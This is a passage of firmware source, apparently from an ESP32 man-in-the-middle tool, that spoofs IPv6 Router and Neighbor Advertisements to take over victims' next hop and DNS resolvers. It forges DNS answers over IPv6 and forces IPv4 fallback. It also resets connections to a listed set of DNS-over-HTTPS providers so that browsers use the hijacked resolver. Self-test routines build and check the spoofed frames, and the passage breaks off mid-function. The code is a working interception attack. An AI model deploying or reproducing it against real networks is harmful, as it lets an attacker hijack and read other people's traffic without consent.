    if (!frame || !dstMac || !gwMac) return 0;
    uint8_t dns[NETSPOOF_RA_MAX_DNS][16];
    memset(dns, 0, sizeof(dns));
    int dnsCount = _raDnsSnapshot(dns);
    if (dnsCount == 0) { // nothing learned yet: keep the EUI-64 guess
        _linkLocalFromMac(gwMac, dns[0]);
        dnsCount = 1;
    }
    uint16_t raLen = (uint16_t)(NETSPOOF_RA_HDR + NETSPOOF_RA_OPT * dnsCount);
    size_t total = 14u + 40u + raLen;
    if (cap < total) return 0;
    memset(frame, 0, total);
    memcpy(frame, dstMac, 6);
    memcpy(frame + 6, s_myMac, 6);
    frame[12] = 0x86;
    frame[13] = 0xDD;

    uint8_t src[16], dst[16];
    _linkLocalFromMac(gwMac, src);
    _linkLocalFromMac(dstMac, dst);

    uint8_t *ip6 = frame + 14;
    ip6[0] = 0x60;
    ip6[4] = (uint8_t)(raLen >> 8);
    ip6[5] = (uint8_t)(raLen & 0xFF); // ICMPv6 payload length
    ip6[6] = 58;                      // next header: ICMPv6
    ip6[7] = 255;                               // hop limit for ND
    memcpy(ip6 + 8, src, 16);
    memcpy(ip6 + 24, dst, 16);

    uint8_t *ra = ip6 + 40;
    ra[0] = 134;  // Router Advertisement
    ra[4] = 64;   // current hop limit
 // ra[5] = 0 (flags: not managed, no other-config - nothing to renew)
    // ra[6..7] = 0 -> router lifetime 0: "not a default router anymore"

    // One RDNSS option (RFC 8106) per known resolver: type 25, length 3
    // (24 bytes), lifetime 0, and the address the client must forget. Using
    // the addresses from the router's own advertisements is what makes the
    // retirement land; `src` (the EUI-64 guess) is only the fallback above.
    for (int i = 0; i < dnsCount; i++) {
        uint8_t *rdnss = ra + NETSPOOF_RA_HDR + i * NETSPOOF_RA_OPT;
        rdnss[0] = 25;
        rdnss[1] = 3;
        // rdnss[2..3] reserved, rdnss[4..7] lifetime 0 (frame is zeroed)
        memcpy(rdnss + 8, dns[i], 16);
    }

    // ICMPv6 checksum over the IPv6 pseudo-header + the whole ICMPv6 message.
    uint32_t acc = 0;
    acc = _sum16(src, 16, acc);
    acc = _sum16(dst, 16, acc);
    acc += raLen; // upper-layer packet length
    acc += 58;    // next header
    acc = _sum16(ra, raLen, acc);
    _put16(ra + 2, _finish16(acc));

    return (uint16_t)total;
}

/// Send the retire-RA above to one poisoned client.
static bool _sendRaRetire(const uint8_t *dstMac, const uint8_t *gwMac) {
    uint8_t frame[NETSPOOF_RA_FRAME];
    uint16_t len = _buildRaRetire(frame, sizeof(frame), dstMac, gwMac);
    if (!len) return false;
    return _tx(frame, len);
}

/// The IPv6 addresses a poisoned client uses as its next hop.
///
/// The retire RA names the resolvers the router advertised (`s_raDns`), and on
/// every network measured so far the DNS resolver *is* the router's link-local
/// address - which is exactly the address the client sends its IPv6 to. Those
/// are the addresses a Neighbor Advertisement has to claim. The EUI-64 guess
/// from the gateway MAC is the fallback before any RA has been seen.
static int _claimTargets(const uint8_t *gwMac, uint8_t out[NETSPOOF_CLAIM_MAX][16]) {
    memset(out, 0, sizeof(uint8_t) * NETSPOOF_CLAIM_MAX * 16);
    int n = s_claimCount;
    if (n > NETSPOOF_CLAIM_MAX) n = NETSPOOF_CLAIM_MAX;
    for (int i = 0; i < n; i++) memcpy(out[i], s_claims[i], 16);
    if (n == 0) {
        _linkLocalFromMac(gwMac, out[0]);
        n = 1;
    }
    return n;
}

/**
 * @brief Build a Neighbor Advertisement claiming @p target6 for @p optionMac.
 *
 * The RA path retires the router (and its RDNSS resolver) so a dual-stack
 * client falls back to IPv4, but that advertisement is advisory: until the
 * client acts on it every IPv6 packet - its DNS query included - goes to the
 * real router, and the IPv6 answer path never sees a query. An unsolicited
 * Neighbor Advertisement with the Override flag replaces the client's
 * neighbour entry for the address the router actually holds, so the next hop
 * becomes this board. It is the IPv6 counterpart of the gratuitous ARP
 * `_poisonPair()` sends, and the same lesson applies: a reply alone is ignored
 * when the entry is already REACHABLE, so the claim is repeated.
 *
 * Hop limit 255 is mandatory (RFC 4861 7.1.2) - a receiver drops an ND message
 * that arrives with anything else, which is a silent failure on the wire.
 *
 * @param solicited   true only for an answer to a solicitation (S=1, O=0);
 *                    both the claim and the restore are unsolicited (S=0),
 *                    because Linux replaces a VALID entry only when Override
 *                    is set - an S=1/O=0 "restore" is silently ignored, which
 *                    left the phone pointed at the board after a stop
 * @param routerFlag  true only when handing the address back to the real
 *                    router: R=1 restores the flag the claim had to clear
 *                    (Linux drops "router" from the entry on an R=0 NA)
 * @return frame length, or 0 when @p cap is too small
 */
static uint16_t _buildNaClaim(
    uint8_t *frame, size_t cap, const uint8_t *dstMac, const uint8_t *optionMac, const uint8_t *target6,
    bool solicited, bool routerFlag
) {
    if (!frame || !dstMac || !optionMac || !target6) return 0;
    const size_t naLen = 32; // type+code+checksum+flags+target (24) + option (8)
    size_t total = 14 + 40 + naLen;
    if (cap < total) return 0;
    memset(frame, 0, total);
    memcpy(frame, dstMac, 6);
    memcpy(frame + 6, s_myMac, 6);
    frame[12] = 0x86;
    frame[13] = 0xDD;

    uint8_t dst[16];
    _linkLocalFromMac(dstMac, dst);

    uint8_t *ip6 = frame + 14;
    ip6[0] = 0x60;
    ip6[4] = (uint8_t)(naLen >> 8);
    ip6[5] = (uint8_t)(naLen & 0xFF);
    ip6[6] = 58;  // ICMPv6
    ip6[7] = 255; // hop limit for ND
    memcpy(ip6 + 8, target6, 16);
    memcpy(ip6 + 24, dst, 16);

    uint8_t *na = ip6 + 40;
    na[0] = 136; // Neighbor Advertisement
    // S=1 only when answering a solicitation, O=1 for an unsolicited claim:
    // Override is what replaces an existing entry.
    na[4] = (uint8_t)((solicited ? 0x40 : 0x20) | (routerFlag ? 0x80 : 0x00));
    memcpy(na + 8, target6, 16);
    na[24] = 2; // target link-layer address
    na[25] = 1; // 8 bytes
    memcpy(na + 26, optionMac, 6);

    uint32_t acc = 0;
    acc = _sum16(target6, 16, acc);
    acc = _sum16(dst, 16, acc);
    acc += naLen;
    acc += 58;
    acc = _sum16(na, naLen, acc);
    _put16(na + 2, _finish16(acc));
    return (uint16_t)total;
}

/// Claim every next-hop address of one poisoned client for this board.
static bool _sendNaClaim(const uint8_t *dstMac, const uint8_t *gwMac) {
    uint8_t targets[NETSPOOF_CLAIM_MAX][16];
    int n = _claimTargets(gwMac, targets);
    uint8_t frame[14 + 40 + 32];
    bool ok = false;
    for (int i = 0; i < n; i++) {
        uint16_t len = _buildNaClaim(frame, sizeof(frame), dstMac, s_myMac, targets[i], false, false);
        if (len && _tx(frame, len)) ok = true;
    }
    if (ok) s_ipv6NaSent++;
    return ok;
}

/// Hand the IPv6 next hop back to the real router when the attack stops.
///
/// The ARP restore above does this for IPv4; without the same for ND the
/// phone's entry keeps pointing at this board and its IPv6 stays dead until
/// the entry goes STALE again. The option carries the router's MAC while the
/// Ethernet source stays this board's: Linux takes the address from the
/// option, and a frame with the AP's client MAC as its radio source is what
/// the AP is most likely to filter.
static void _restoreNaClaim(const NetSpoofPair &p) {
    uint8_t targets[NETSPOOF_CLAIM_MAX][16];
    int n = _claimTargets(p.gatewayMac, targets);
    uint8_t frame[14 + 40 + 32];
    for (int round = 0; round < 3; round++) {
        for (int i = 0; i < n; i++) {
            uint16_t len =
                _buildNaClaim(frame, sizeof(frame), p.targetMac, p.gatewayMac, targets[i], false, true);
            if (len) _tx(frame, len);
        }
        vTaskDelay(pdMS_TO_TICKS(5));
    }
}

/**
 * @brief Deterministic checks for the three hardening knobs, run from the console.
 *
 * Builds the frames instead of hoping a live target is present: the RA is
 * parsed back for its router lifetime, RDNSS count and zero lifetimes, the
 * pinned DNS answer for the TTL the tunable asked for, and the ARP pre-warm
 * pair for the real identities it must carry. `mitm selftest` prints the
 * lines and tools/tests/t55_mitm_batch.py asserts on them (and recomputes the
 * ICMPv6 checksum from the hex).
 */
// Built further down, used by the IPv6 DNS selftest below.
static size_t _buildUdp6Raw(
    uint8_t *frame, size_t cap, const uint8_t *src6, const uint8_t *dst6, const uint8_t *dstMac,
    uint16_t srcPort, uint16_t dstPort, const uint8_t *payload, size_t payloadLen
);

String netspoof_selftest() {
    String out;

    uint8_t victim[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
    uint8_t gw[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE};
    uint8_t raFrame[NETSPOOF_RA_FRAME];
    uint16_t raLen = _buildRaRetire(raFrame, sizeof(raFrame), victim, gw);
    uint16_t routerLifetime = 0xFFFF;
    int rdnss = 0, zeroLifetimes = 0;
    if (raLen >= 14 + 40 + NETSPOOF_RA_HDR) {
        const uint8_t *ra = raFrame + 54; // 14 eth + 40 IPv6
        routerLifetime = ((uint16_t)ra[6] << 8) | ra[7];
        size_t off = NETSPOOF_RA_HDR, end = (size_t)raLen - 54;
        while (off + 8 <= end) {
            size_t olen = (size_t)ra[off + 1] * 8;
            if (olen < 8) break;
            if (ra[off] == 25 && olen >= 24) {
                rdnss++;
                if (ra[off + 4] == 0 && ra[off + 5] == 0 && ra[off + 6] == 0 && ra[off + 7] == 0)
                    zeroLifetimes++;
            }
            off += olen;
        }
    }
    out += "selftest RA len=" + String(raLen) + " router_lifetime=" + String(routerLifetime) +
           " rdnss=" + String(rdnss) + " zero=" + String(zeroLifetimes) + " hex=";
    for (uint16_t i = 0; i < raLen && i < 180; i++) {
        char b[3];
        snprintf(b, sizeof(b), "%02x", raFrame[i]);
        out += b;
    }
    out += "\n";

    uint8_t tIp[4] = {192, 168, 1, 9}, gIp[4] = {192, 168, 1, 1};
    uint8_t f[42];
    _buildArpFrame(f, victim, gw, gIp, victim, tIp, ARP_OP_REQUEST);
    uint16_t op = ((uint16_t)f[20] << 8) | f[21];
    bool targetOk = memcmp(f + 22, gw, 6) == 0 && memcmp(f + 28, gIp, 4) == 0 && memcmp(f + 38, tIp, 4) == 0;
    _buildArpFrame(f, gw, victim, tIp, gw, gIp, ARP_OP_REQUEST);
    bool gatewayOk = memcmp(f + 22, victim, 6) == 0 && memcmp(f + 28, tIp, 4) == 0;
    out += "selftest ARP op=" + String(op) + " target_dir=" + String(targetOk ? 1 : 0) +
           " gateway_dir=" + String(gatewayOk ? 1 : 0) + "\n";

    uint8_t dns[512];
    uint32_t ttl = _dnsPinnedTtl();
    size_t dlen = wifi_build_dns_response(dns, sizeof(dns), 0x1234, "selftest.invalid", "192.0.2.7", ttl);
    uint32_t answerTtl = 0xFFFFFFFF;
    size_t qEnd = 12;
    int guard = 0;
    if (dlen > 12) {
        while (qEnd < dlen && dns[qEnd] != 0 && guard++ < 120) qEnd += (size_t)dns[qEnd] + 1;
        qEnd += 1 + 4; // root label, qtype, qclass
        if (qEnd + 10 <= dlen) { // answer name pointer(2) type(2) class(2) ttl(4)
            size_t t = qEnd + 6;
            answerTtl = ((uint32_t)dns[t] << 24) | ((uint32_t)dns[t + 1] << 16) |
                        ((uint32_t)dns[t + 2] << 8) | dns[t + 3];
        }
    }
    out += "selftest DNS pttl=" + String(ttl) + " answer_ttl=" + String(answerTtl) +
           " len=" + String(dlen) + "\n";
    // 1.6 item 1: the IPv6 DNS answer path, built and parsed back. The UDP
    // checksum is mandatory over IPv6 and a wrong one is dropped without a
    // trace at the client, so the test recomputes it from the pseudo-header.
    {
        uint8_t dns6[512];
        uint8_t frame6[NETSPOOF_FRAME_MAX];
        uint8_t src6[16], dst6[16], mac6[6] = {0x02, 0x21, 0x22, 0x23, 0x24, 0x25};
        _linkLocalFromMac(gw, src6);
        _linkLocalFromMac(victim, dst6);
        size_t d6 =
            wifi_build_dns_response(dns6, sizeof(dns6), 0x4321, "selftest.invalid", "192.0.2.7", ttl);
        size_t f6 = _buildUdp6Raw(frame6, sizeof(frame6), src6, dst6, mac6, 53, 5353, dns6, d6);
        int v6ok = 0, udp6ok = 0, ck6ok = 0, addr6ok = 0;
        uint16_t ulen6 = 0;
        if (f6 >= 14 + 40 + 8) {
            const uint8_t *ip6 = frame6 + 14;
            v6ok = (ip6[0] >> 4) == 6;
            udp6ok = ip6[6] == 17;
            ulen6 = ((uint16_t)ip6[4] << 8) | ip6[5];
            addr6ok = memcmp(ip6 + 8, src6, 16) == 0 && memcmp(ip6 + 24, dst6, 16) == 0;
            uint32_t a6 = 0;
            a6 = _sum16(ip6 + 8, 16, a6);
            a6 = _sum16(ip6 + 24, 16, a6);
            a6 += ulen6;
            a6 += 17;
            a6 = _sum16(ip6 + 40, ulen6, a6);
            // _finish16() returns the ones-complement of the folded sum, so a
            // datagram that already carries the right checksum folds to 0.
            ck6ok = _finish16(a6) == 0;
        }
        out += "selftest IPv6DNS len=" + String(f6) + " v6=" + String(v6ok) + " udp=" +
               String(udp6ok) + " addr=" + String(addr6ok) + " cksum=" + String(ck6ok) + " hex=";
        for (size_t i = 0; i < f6 && i < 120; i++) {
            char b[3];
            snprintf(b, sizeof(b), "%02x", frame6[i]);
            out += b;
        }
        out += "\n";
    }
    // The ND claim that makes the answer path above reachable on a real
    // client: parsed back here for the target address, the link-layer option
    // and the mandatory IPv6 checksum.
    {
        uint8_t naFrame[14 + 40 + 32];
        uint8_t target6[16];
        _linkLocalFromMac(gw, target6);
        uint16_t naLen = _buildNaClaim(naFrame, sizeof(naFrame), victim, s_myMac, target6, false, false);
        int typeOk = 0, targetOk = 0, optOk = 0, naCk = 0;
        if (naLen >= 14 + 40 + 32) {
            const uint8_t *ip6 = naFrame + 14;
            const uint8_t *na = ip6 + 40;
            typeOk = ip6[6] == 58 && ip6[7] == 255 && na[0] == 136;
            targetOk = memcmp(ip6 + 8, target6, 16) == 0 && memcmp(na + 8, target6, 16) == 0;
            optOk = na[24] == 2 && na[25] == 1 && memcmp(na + 26, s_myMac, 6) == 0;
            uint32_t a = 0;
            a = _sum16(ip6 + 8, 16, a);
            a = _sum16(ip6 + 24, 16, a);
            a += 32; // ICMPv6 payload length
            a += 58; // next header
            a = _sum16(na, 32, a);
            naCk = _finish16(a) == 0;
        }
        out += "selftest ND len=" + String(naLen) + " type=" + String(typeOk) +
               " target=" + String(targetOk) + " opt=" + String(optOk) + " cksum=" +
               String(naCk) + " hex=";
        for (uint16_t i = 0; i < naLen && i < 120; i++) {
            char b[3];
            snprintf(b, sizeof(b), "%02x", naFrame[i]);
            out += b;
        }
        out += "\n";
    }
    // The extension-header walk: one hop-by-hop header in front of a real DNS
    // question must be followed, and a fragment header must be refused. Both
    // frames are printed as hex, so a host-side driver walks the chain itself
    // instead of trusting the offsets reported here.
    {
        static const uint8_t qClientMac[6] = {0x02, 0x11, 0x22, 0x33, 0x44, 0x55};
        static const uint8_t qServerMac[6] = {0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE};

        uint8_t dnsq[12 + 32];
        memset(dnsq, 0, sizeof(dnsq));
        dnsq[0] = 0x12; // txid
        dnsq[1] = 0x34;
        dnsq[2] = 0x01; // RD
        dnsq[4] = 0x00; // QDCOUNT 1
        dnsq[5] = 0x01;
        size_t dq = 12;
        dnsq[dq++] = 8;
        memcpy(dnsq + dq, "selftest", 8);
        dq += 8;
        dnsq[dq++] = 7;
        memcpy(dnsq + dq, "invalid", 7);
        dq += 7;
        dnsq[dq++] = 0;
        dnsq[dq++] = 0x00; // QTYPE A
        dnsq[dq++] = 0x01;
        dnsq[dq++] = 0x00; // QCLASS IN
        dnsq[dq++] = 0x01;

        uint8_t ext[14 + 40 + 8 + 8 + sizeof(dnsq)];
        memset(ext, 0, sizeof(ext));
        size_t extLen = 14 + 40 + 8 + 8 + dq;
        memcpy(ext, qServerMac, 6);     // eth dst: the resolver being asked
        memcpy(ext + 6, qClientMac, 6); // eth src: the client
        ext[12] = 0x86;
        ext[13] = 0xDD;
        uint8_t *e6 = ext + 14;
        e6[0] = 0x60;
        uint16_t xplen = (uint16_t)(8 + 8 + dq); // hop-by-hop + UDP + question
        e6[4] = (uint8_t)(xplen >> 8);
        e6[5] = (uint8_t)(xplen & 0xFF);
        e6[6] = 0;   // next header: hop-by-hop
        e6[7] = 64;  // hop limit
        _linkLocalFromMac(qClientMac, e6 + 8);
        _linkLocalFromMac(qServerMac, e6 + 24);
        e6[40] = 17; // next header behind the hop-by-hop header
        e6[41] = 0;  // header length 0 -> 8 bytes
        uint8_t *xudp = e6 + 48;
        xudp[0] = 0x04;
        xudp[1] = 0xD2; // source port 1234
        xudp[2] = 0x00;
        xudp[3] = 53; // destination port 53
        uint16_t xulen = (uint16_t)(8 + dq);
        xudp[4] = (uint8_t)(xulen >> 8);
        xudp[5] = (uint8_t)(xulen & 0xFF);
        memcpy(xudp + 8, dnsq, dq);
        // The query's UDP checksum stays zero: this frame only exercises the
        // walk and is never transmitted, so t57 does not assert one on it.

        uint8_t xnext = 0;
        const uint8_t *xl4 = nullptr;
        size_t xlen = 0;
        bool xok = _ipv6L4(e6, extLen - 14, &xnext, &xl4, &xlen);
        int xoff = xok ? (int)(xl4 - e6) : -1;
        int xport = (xok && xlen >= 8) ? (int)((xl4[2] << 8) | xl4[3]) : -1;
        char xname[80] = {0};
        uint16_t xtxid = 0, xqtype = 0, xqclass = 0;
        bool xq = xok && xnext == 17 && xlen >= 8 + 12 &&
                  _dnsQuestion(xl4 + 8, xlen - 8, &xtxid, xname, sizeof(xname), &xqtype, &xqclass);

        uint8_t frag[14 + 40 + 8 + 8];
        memset(frag, 0, sizeof(frag));
        uint8_t *f6 = frag + 14;
        f6[0] = 0x60;
        f6[5] = 16;
        f6[6] = 44; // fragment header: refused by design
        f6[40] = 17;
        bool fragRefused = !_ipv6L4(f6, sizeof(frag) - 14, &xnext, &xl4, &xlen);

        out += "selftest IPv6EXT hbh=" + String(xoff) + " port=" + String(xport) +
               " frag=" + String(fragRefused ? 1 : 0) + " q=" +
               String(xq ? xname : "-") + " qt=" + String(xq ? (int)xqtype : -1) + " hex=";
        for (size_t i = 0; i < extLen; i++) {
            char hb[3];
            snprintf(hb, sizeof(hb), "%02x", ext[i]);
            out += hb;
        }
        out += " fraghex=";
        for (size_t i = 0; i < sizeof(frag); i++) {
            char hb[3];
            snprintf(hb, sizeof(hb), "%02x", frag[i]);
            out += hb;
        }
        out += "\n";
    }
    // What the Neighbor Advertisement will claim: 0 means the EUI-64 fallback.
    out += "selftest claims n=" + String(s_claimCount);
    if (s_claimCount > 0) {
        char cb[48];
        _claimFormat(s_claims[0], cb, sizeof(cb));
        out += " first=" + String(cb);
    } else {
        out += " first=-";
    }
    out += "\n";
    return out;
}

/**
 * @brief Tell a client that a dropped QUIC/DoQ datagram has no listener.
 *
 * A silent drop leaves the HTTP/3 client waiting for its own blackhole timer
 * (Chrome's is seconds, and a media app can sit on it), so the TCP fallback is
 * slow or never happens. An ICMPv4 destination-unreachable / port-unreachable
 * is what a captive portal sends and makes the client retry over TCP at once.
 *
 * The quote is the original IP header plus the first 8 bytes (the UDP header),
 * which is all RFC 792 asks for and all the client needs to match the flow. The
 * source is this board: while the ARP pair is up the victim accepts frames from
 * this MAC, and the message is a report about its own datagram, not a claim
 * about the remote host.
 *
 * @param victimMac  the client the datagram came from
 * @param victimIp   its IPv4 address (host order)
 * @param ip         the original IPv4 header
 * @param ihl        its header length in bytes
 * @param totalIpLen the original IPv4 total length
 */
static bool _sendIcmpPortUnreachable(
    const uint8_t *victimMac, uint32_t victimIp, const uint8_t *ip, uint16_t ihl, uint16_t totalIpLen
) {
    uint32_t myIp = (uint32_t)WiFi.localIP();
    if (myIp == 0 || victimMac == NULL || ip == NULL || ihl < 20) return false;
    uint16_t quote = (uint16_t)(ihl + 8); // IP header + first 8 bytes of the datagram
    if (quote > totalIpLen) quote = totalIpLen;
    uint16_t len = (uint16_t)(14 + 20 + 8 + quote);
    if (len < 60) len = 60; // ethernet pads short frames
    if (len > NETSPOOF_FRAME_MAX) return false;

    uint8_t frame[NETSPOOF_FRAME_MAX];
    memset(frame, 0, len);
    memcpy(frame, victimMac, 6);
    memcpy(frame + 6, s_myMac, 6);
    _put16(frame + 12, 0x0800);

    uint8_t *oip = frame + 14;
    oip[0] = 0x45;                                  // version 4, 20-byte header
    oip[8] = 64;                                    // TTL
    oip[9] = 1;                                     // ICMP
    _put16(oip + 2, (uint16_t)(20 + 8 + quote));    // total length
    memcpy(oip + 12, &myIp, 4);                     // source: this board
    memcpy(oip + 16, &victimIp, 4);                 // destination: the client
    _put16(oip + 10, _finish16(_sum16(oip, 20, 0)));

    uint8_t *icmp = oip + 20;
    icmp[0] = 3; // destination unreachable
    icmp[1] = 3; // port unreachable
    memcpy(icmp + 8, ip, quote);
    _put16(icmp + 2, _finish16(_sum16(icmp, (size_t)(8 + quote), 0)));

    return _tx(frame, len);
}

/// True when a TLS ClientHello names a DNS-over-HTTPS endpoint.
///
/// While traffic is bridged a DoH connection would simply succeed, and the
/// browser would resolve everything itself without ever asking this engine.
/// These flows are reset on purpose so the browser falls back to the system
/// resolver - the same thing a captive portal does. The SNI is cleartext in the
/// ClientHello, so a bounded case-insensitive scan is enough.
static bool _tlsLooksLikeDoh(const uint8_t *data, uint16_t len) {
    static const char *kMarkers[] = {
        "cloudflare-dns.com", "dns.google", "nextdns.io", "doh.opendns.com",
        "dns.quad9.net",     "dns.adguard",  "dns.mullvad.net", "dns.alidns.com",
        "doh.pub",           "dns.pub",      "doh.360.cn",      "dns.google.com",
        // DoH-first browsers (DuckDuckGo, Brave, ControlD, CleanBrowsing) keep
        // their own resolver unless its endpoint is refused. Resetting these
        // makes the browser fall back to the system resolver this engine answers.
        "dns.duckduckgo.com", "doh.duckduckgo.com", "dns.brave.com", "doh.controld.com",
        "doh.cleanbrowsing.org", "dns.sb", "doh.libredns.gr", "doh.opendns.com",
        "dns.nextdns.io",     "doh.mullvad.net",   "dns.adguard-dns.com",
    };
    if (!data || len < 8) return false;
    for (size_t m = 0; m < sizeof(kMarkers) / sizeof(kMarkers[0]); m++) {
        const char *needle = kMarkers[m];
        size_t nlen = strlen(needle);
        if (nlen > len) continue;
        for (size_t i = 0; i + nlen <= len; i++) {
            size_t k = 0;
            while (k < nlen) {
                char c = (char)data[i + k];
                if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
                if (c != needle[k]) break;
                k++;
            }
            if (k == nlen) return true;
        }
    }
    return false;
}

// Defined with the other interceptors below (it reuses their header parsers).
static void _observeFrame(
    const uint8_t *frame, uint16_t total, uint8_t ihl, uint8_t proto, uint32_t srcIp, uint32_t dstIp
);

/// 1.6 item 1, first step: note a DNS query that arrives over IPv6.
///
/// Counts every one (`ipv6Dns` in `htmlint status`) and prints the first eight
/// distinct name/type pairs on the console, so the IPv6 answer path can be built
/// against what a dual-stack client actually asks for instead of a guess.
static void _ipv6DnsNote(const uint8_t *v6, size_t avail) {
    struct IPv6Note {
        char name[48];
        uint16_t type;
    };
    static IPv6Note seen[8];
    static size_t seenCount = 0;
    if (avail < 48) return;
    if ((v6[0] >> 4) != 6) return;
    if (v6[6] != 17) return; // UDP only
    const uint8_t *udp = v6 + 40;
    const uint16_t sport = (uint16_t)((udp[0] << 8) | udp[1]);
    const uint16_t dport = (uint16_t)((udp[2] << 8) | udp[3]);
    const uint16_t udpLen = (uint16_t)((udp[4] << 8) | udp[5]);
    if (sport == 53 || dport != 53 || udpLen < 20) return;
    if ((size_t)udpLen - 8 > avail - 48) return;
    uint16_t txid = 0, qtype = 0, qclass = 0;
    char name[48];
    if (!_dnsQuestion(udp + 8, (size_t)(udpLen - 8), &txid, name, sizeof(name), &qtype, &qclass)) {
        return;
    }
    s_ipv6Dns++;
    for (size_t i = 0; i < seenCount; i++) {
        if (seen[i].type == qtype && strcmp(seen[i].name, name) == 0) return;
    }
    if (seenCount >= 8) return;
    snprintf(seen[seenCount].name, sizeof(seen[seenCount].name), "%s", name);
    seen[seenCount].type = qtype;
    seenCount++;
    Serial.printf("[NETSPOOF] IPv6 DNS %s type=%u (recorded, not answered)\n", name, (unsigned)qtype);
}

// -- IPv6 DNS answers (1.6 item 1) -----------------------------------------
//
// A dual-stack client whose resolver comes from an RDNSS advertisement or from
// DHCPv6 asks its A and AAAA questions over IPv6. Those queries used to be
// counted and dropped (`ipv6Dns` climbing while the IPv4 path saw `queries=0`),
// so a phone on such a network never reached a rule at all. The answer below is
// the same DNS payload the IPv4 path builds, carried in a UDP/53 datagram over
// IPv6 from the address the client sent the query to - the only source address
// it will accept an answer from.

/// Lay out one Ethernet/IPv6/UDP frame. Returns its length, 0 on overflow.
///
/// The UDP checksum is mandatory over IPv6: a zero checksum means "no checksum"
/// in IPv4, and a receiver rejects a UDP/53 datagram that carries one. It is
/// computed over the IPv6 pseudo-header (source, destination, 32-bit
/// upper-layer length, next header) plus the whole UDP datagram.
static size_t _buildUdp6Raw(
    uint8_t *frame, size_t cap, const uint8_t *src6, const uint8_t *dst6, const uint8_t *dstMac,
    uint16_t srcPort, uint16_t dstPort, const uint8_t *payload, size_t payloadLen
) {
    if (!frame || !src6 || !dst6 || !dstMac) return 0;
    size_t l4Len = 8 + payloadLen;
    size_t total = 14 + 40 + l4Len;
    if (l4Len > 0xFFFF || total > cap) return 0;

    memset(frame, 0, 54);
    memcpy(frame, dstMac, 6);
    memcpy(frame + 6, s_myMac, 6);
    _put16(frame + 12, 0x86DD);

    uint8_t *ip6 = frame + 14;
    ip6[0] = 0x60; // version 6, no traffic class, no flow label
    _put16(ip6 + 4, (uint16_t)l4Len);
    ip6[6] = 17; // UDP
    ip6[7] = 64; // hop limit
    memcpy(ip6 + 8, src6, 16);
    memcpy(ip6 + 24, dst6, 16);

    uint8_t *udp = ip6 + 40;
    _put16(udp, srcPort);
    _put16(udp + 2, dstPort);
    _put16(udp + 4, (uint16_t)l4Len);
    _put16(udp + 6, 0);
    if (payloadLen) memcpy(udp + 8, payload, payloadLen);

    uint32_t acc = 0;
    acc = _sum16(src6, 16, acc);
    acc = _sum16(dst6, 16, acc);
    acc += (uint32_t)l4Len;
    acc += 17;
    acc = _sum16(udp, l4Len, acc);
    uint16_t sum = _finish16(acc);
    _put16(udp + 6, sum == 0 ? 0xFFFF : sum);
    return total;
}

/// Put one IPv6/UDP datagram on the station link.
static bool _txUdp6Raw(
    const uint8_t *src6, const uint8_t *dst6, const uint8_t *dstMac, uint16_t srcPort,
    uint16_t dstPort, const uint8_t *payload, size_t payloadLen
) {
    if (!s_txFrame) return false;
    size_t total = _buildUdp6Raw(
        s_txFrame, NETSPOOF_TX_MAX, src6, dst6, dstMac, srcPort, dstPort, payload, payloadLen
    );
    return total && _tx(s_txFrame, total);
}

/**
 * @brief Answer one DNS query that arrived over IPv6.
 *
 * Runs in the receive hook and mirrors the IPv4 answer rules: AAAA/SVCB/HTTPS
 * get an empty NOERROR while a guard is armed (the client must fall back to the
 * IPv4/TCP path this engine can see), and an A query gets the same pinned or
 * TLS-endpoint answer the IPv4 path gives - delivered over IPv6, which is what
 * makes a phone whose resolver is IPv6-only useful again.
 *
 * @return true when the frame was consumed (an answer was sent), false to let
 *         the caller keep its old behaviour (record and/or drop, or bridge)
 */
static bool _handleIpv6Dns(const uint8_t *frame, size_t total) {
    if (!_mitmFallbackGuard()) return false; // recon / passthrough: leave IPv6 alone
    if (!s_l4 || !s_txFrame) return false;
    if (!frame || total < 14 + 40 + 8 + 12) return false;
    const uint8_t *v6 = frame + 14;
    if ((v6[0] >> 4) != 6) return false;
    // Walk the extension-header chain: a query behind a hop-by-hop header is a
    // normal datagram, not a malformed one, and it used to fall to the drop.
    uint8_t nh = 0;
    const uint8_t *udp = nullptr;
    size_t udpAvail = 0;
    if (!_ipv6L4(v6, total - 14, &nh, &udp, &udpAvail) || nh != 17) return false;
    if (udpAvail < 8 + 12) return false;

    uint16_t sport = ((uint16_t)udp[0] << 8) | udp[1];
    uint16_t dport = ((uint16_t)udp[2] << 8) | udp[3];
    uint16_t ulen = ((uint16_t)udp[4] << 8) | udp[5];
    if (dport != 53 || sport == 53) return false; // only queries, never answers
    if (ulen < 8 + 12 || ulen > udpAvail) return false;

    const uint8_t *q = udp + 8;
    size_t qlen = (size_t)ulen - 8;
    uint16_t txid = 0, qtype = 0, qclass = 0;
    char name[80];
    if (!_dnsQuestion(q, qlen, &txid, name, sizeof(name), &qtype, &qclass)) return false;
    // End of the question section, walked here because _dnsQuestionEnd() is
    // defined further down the file than this hook.
    size_t qEnd = 12;
    while (qEnd < qlen && q[qEnd] != 0 && qEnd < 300) qEnd += (size_t)q[qEnd] + 1;
    qEnd += 1 + 4; // root label, qtype, qclass
    if (qEnd > qlen) return false;

    s_ipv6Dns++; // counted here; the note below only sees what this leaves

    // Reply from the resolver the client asked, to the client's own address.
    const uint8_t *client6 = v6 + 8;
    const uint8_t *resolver6 = v6 + 24;
    const uint8_t *clientMac = frame + 6;
    // The resolver this client really uses is now known from its own packet, so
    // the claim keeps working even when the RA never named it (stateful DHCPv6).
    _claimAdd(resolver6);

    if (qtype == 28 || qtype == 64 || qtype == 65) {
        uint8_t *d = s_l4;
        if (qEnd > NETSPOOF_FRAME_MAX) return false;
        memcpy(d, q, qEnd);
        d[2] = 0x81; // QR=1, RD=1
        d[3] = 0x80; // RA=1, RCODE=NOERROR
        memset(d + 4, 0, 8);
        d[5] = 1; // QDCOUNT
        if (!_txUdp6Raw(resolver6, client6, clientMac, 53, sport, d, qEnd)) return false;
        s_ipv6Answers++;
        s_svcbSuppressed++;
        if (bruceConfig.usbDebug) {
            Serial.printf(
                "[NETSPOOF] IPv6 DNS %s type=%u -> empty (IPv4 fallback)\n",
                name,
                (unsigned)qtype
            );
        }
        return true;
    }

    if (qtype != 1) return false; // only A is answered, as on the IPv4 path

    IPAddress answer;
    bool haveAnswer = false;
    if (s_httpsActive && WiFi.isConnected()) {
        answer = WiFi.localIP();
        haveAnswer = (uint32_t)answer != 0;
    }
